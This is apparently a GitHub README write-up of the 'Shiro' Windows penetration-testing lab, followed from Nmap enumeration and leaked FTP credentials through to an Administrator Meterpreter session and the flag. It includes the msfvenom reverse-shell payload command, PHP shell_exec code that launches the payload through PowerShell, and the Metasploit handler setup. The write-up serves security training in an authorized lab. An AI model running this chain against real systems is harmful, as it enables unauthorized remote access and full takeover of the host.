# Shiro – Cybersecurity Lab

## 📌 Overview

Shiro is a Windows penetration testing lab focused on network enumeration, FTP credential discovery, file upload, web directory enumeration, and unauthenticated remote code execution.

The assessment begins with identifying exposed services on the target Windows machine. The web server reveals FTP credentials in an assignment-submission notice. These credentials provide access to the FTP service, where a Windows Meterpreter reverse shell executable can be uploaded.

Further web enumeration identifies a PHP Utility Belt application under the `/dev/` directory. This application accepts and executes arbitrary PHP code without authentication. It is used to locate the uploaded executable and launch it through PowerShell.

The resulting Meterpreter session provides access as `SHIRO\Administrator`, allowing retrieval of the final flag without a separate privilege-escalation step.

## 🎯 Objectives

- Perform network and service enumeration.
- Identify exposed FTP, HTTP, and other services.
- Discover credentials disclosed by a web application.
- Authenticate to the FTP service.
- Generate and upload a Windows reverse shell payload.
- Enumerate hidden web directories.
- Identify an unauthenticated PHP code execution vulnerability.
- Locate the uploaded executable on the Windows filesystem.
- Execute the payload using PowerShell.
- Obtain an Administrator-level Meterpreter session.
- Retrieve the final flag.

## 🖥️ Lab Information

| Category | Details |
|---|---|
| Machine Name | Shiro |
| Target IP | `10.0.0.218` |
| Hostname | Unfold |
| Operating System | Windows |
| Domain | N/A |
| FTP Credentials | `student:mywork` |
| FTP Server | FileZilla Server 0.9.41 beta |
| Web Server | Apache 2.4.56 |
| PHP Version | PHP 8.2.4 |
| Database Service | Microsoft SQL/MariaDB listener on port 3306 |
| Initial Access | FTP upload and web command execution |
| Final Access | `SHIRO\Administrator` |

## 🛠️ Tools Used

- Kali Linux
- Nmap
- DIRB
- FTP
- msfvenom
- Netcat / Metasploit
- Metasploit Framework
- PHP Utility Belt
- PowerShell
- Windows Command Prompt

## 🔍 Methodology

### 1. Port Scanning and Service Enumeration

An initial Nmap scan is performed against the target:

```bash
nmap 10.0.0.218
```

A full version-detection scan is used to identify running services:

```bash
nmap -sV -p- 10.0.0.218
```

The report identifies the following services and components:

| Port | Service / Component | Details |
|---|---|---|
| 21 | FTP | FileZilla Server 0.9.41 beta |
| 80 | HTTP | Apache 2.4.56 |
| 443 | HTTPS | Web service |
| 3306 | Database | Microsoft SQL/MariaDB listener identified in report |
| 5357 | HTTP-related service | Windows service |
| Other | Windows services | RPC and NetBIOS-related services |

The scan and host-script results indicate that the target is a Windows machine with multiple potential attack surfaces.

### 2. Credential Disclosure on the Web Server

The target web server is accessed through a browser:

```text
http://10.0.0.218/
```

The page displays an assignment-submission notice requesting users to log in to FTP and submit their documents.

The page exposes valid FTP credentials in plain text.

**Discovered credentials:**

| Username | Password |
|---|---|
| student | mywork |

These credentials provide the first foothold into the FTP service.

### 3. Building a Windows Reverse Shell Payload

A Windows x64 Meterpreter reverse TCP payload is generated using msfvenom.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.156 LPORT=1234 -f exe -o kir.exe
```

**Payload details:**

| Parameter | Value |
|---|---|
| Payload | windows/x64/meterpreter/reverse_tcp |
| LHOST | `10.0.0.156` |
| LPORT | `1234` |
| Output Format | EXE |
| Output File | `kir.exe` |

The generated executable is named `kir.exe`.

### 4. Testing and Using the FTP Upload

The FTP service is accessed using the credentials discovered on the web page.

```bash
ftp 10.0.0.218
```

Enter the credentials when prompted:

```text
Username: student
Password: mywork
```

The FTP server accepts the login and permits file uploads.

The generated executable is transferred using:

```text
put kir.exe
```

The transfer completes successfully, confirming that the FTP account can upload files to the server.

At this stage, the exact filesystem location of the uploaded executable is not yet known.

### 5. Web Directory Enumeration

DIRB is used to discover hidden directories and files on the web server:

```bash
dirb http://10.0.0.218/ common.txt -w
```

The scan identifies a `/dev/` directory containing an `index.php` file.

The following URL is accessed:

```text
http://10.0.0.218/dev/index.php
```

The page displays an application titled **PHP Utility Belt**.

### 6. Identifying Remote Code Execution

The PHP Utility Belt application provides a text area for PHP code and a Run button.

Testing reveals that the application executes submitted PHP code on the Windows host without requiring authentication.

This provides an unauthenticated remote code execution capability.

The PHP `shell_exec()` function is used to execute Windows commands through the application.

### 7. Locating the Uploaded Payload

Because the FTP and web server filesystem mapping is not initially known, a Windows file-search command is executed through PHP Utility Belt.

The report uses:

```php
<?php
$command = "where /r C:\\ kir.exe";
$output = shell_exec($command);
echo $output;
?>
```

The command searches the C: drive for the uploaded executable.

**Discovered payload location:**

```text
C:\docs\kir.exe
```

This confirms that the FTP upload placed the executable inside the `C:\docs\` directory.

### 8. Executing the Payload Through PowerShell

A Metasploit handler is configured on the attacking machine using the same payload and callback settings used during payload generation.

The PHP Utility Belt application is then used to execute the uploaded file through PowerShell.

The report uses:

```php
<?php
$command = "powershell -NoProfile -Command \"Start-Process -FilePath 'C:\\docs\\kir.exe'\"";
$output = shell_exec($command);
echo $output;
?>
```

The `Start-Process` PowerShell command launches the uploaded executable.

Once the executable runs, it initiates a reverse connection to the attacking machine.

### 9. Catching the Meterpreter Session

The Metasploit `exploit/multi/handler` module is configured with the Windows x64 reverse TCP payload.

Handler configuration:

```text
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.0.156
set LPORT 1234
run
```

When `kir.exe` executes on the target, the handler receives the reverse connection.

A Meterpreter session opens successfully.

### 10. Verifying Administrator Access

The current identity is checked using:

```text
getuid
```

The output confirms:

```text
Server username: SHIRO\Administrator
```

A Windows command shell is opened:

```text
shell
```

The system reports:

```text
Microsoft Windows [Version 10.0.17763.1]
```

This confirms that the reverse shell is running with Administrator privileges.

**Important:** No separate Windows privilege-escalation technique was required in this lab. The payload executed under the Administrator identity, as documented in the report.

### 11. Post-Exploitation and Flag Retrieval

The Administrator's desktop directory is accessed:

```cmd
cd C:\Users\Administrator\Desktop
```

The directory contents are listed:

```cmd
dir
```

A file named `flag.txt` is identified.

The flag is displayed using:

```cmd
type flag.txt
```

**Final Flag:**

```text
03190f1993566f487d48a7fad56518b8
```

## 🔐 Key Findings

| Finding | Description |
|---|---|
| Credential Disclosure | FTP credentials were exposed in plain text on the web page. |
| FTP File Upload | The FTP account permitted uploading an executable to the target. |
| Directory Discovery | DIRB identified the `/dev/` directory and its PHP application. |
| Unauthenticated Code Execution | PHP Utility Belt executed submitted PHP code without authentication. |
| File Location Discovery | Windows commands identified the uploaded executable at `C:\docs\kir.exe`. |
| Payload Execution | PowerShell launched the uploaded reverse shell executable. |
| Administrator Access | The resulting Meterpreter session ran as `SHIRO\Administrator`. |

## 🧠 Skills Learned

- Nmap port and service enumeration.
- Windows service identification.
- Web application enumeration.
- Credential disclosure analysis.
- FTP authentication and file transfer.
- Windows payload generation using msfvenom.
- DIRB directory enumeration.
- PHP command execution.
- Windows filesystem enumeration.
- PowerShell process execution.
- Metasploit handler configuration.
- Meterpreter session management.
- Windows Administrator access verification.
- Post-exploitation and flag retrieval.

## 📸 Screenshots

Suggested screenshot names for GitHub:

```text
Shiro/
├── README.md
├── Shiro.pdf
└── Screenshots/
    ├── 01-nmap-full-port-scan.png
    ├── 02-web-server-credential-disclosure.png
    ├── 03-msfvenom-payload-generation.png
    ├── 04-ftp-login.png
    ├── 05-ftp-payload-upload.png
    ├── 06-dirb-directory-enumeration.png
    ├── 07-php-utility-belt.png
    ├── 08-php-command-execution.png
    ├── 09-payload-location-discovery.png
    ├── 10-powershell-payload-execution.png
    ├── 11-metasploit-handler.png
    ├── 12-meterpreter-session.png
    ├── 13-administrator-identity.png
    └── 14-final-flag.png
```

## ⚠️ Security Recommendations

- Never expose usernames and passwords in public web pages.
- Use strong, unique credentials for FTP accounts.
- Disable FTP write access unless it is specifically required.
- Prefer secure file-transfer protocols such as SFTP.
- Restrict executable file uploads and validate uploaded content.
- Protect administrative utilities with authentication and authorization.
- Never allow unauthenticated applications to execute arbitrary PHP code.
- Restrict PowerShell execution and monitor suspicious process creation.
- Run web applications and FTP services with least-privileged accounts.
- Monitor unusual executable uploads and outbound network connections.

## 📁 Repository Structure

```text
Shiro/
├── README.md
├── Shiro.pdf
└── Screenshots/
    ├── 01-nmap-full-port-scan.png
    ├── 02-web-server-credential-disclosure.png
    ├── 03-msfvenom-payload-generation.png
    └── ...
```

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security

GitHub: [gkiran0](https://github.com/gkiran0)

## ⚖️ Disclaimer

This documentation is prepared for educational purposes and authorized cybersecurity lab practice only. The techniques demonstrated should only be used in systems and environments where explicit permission has been granted.
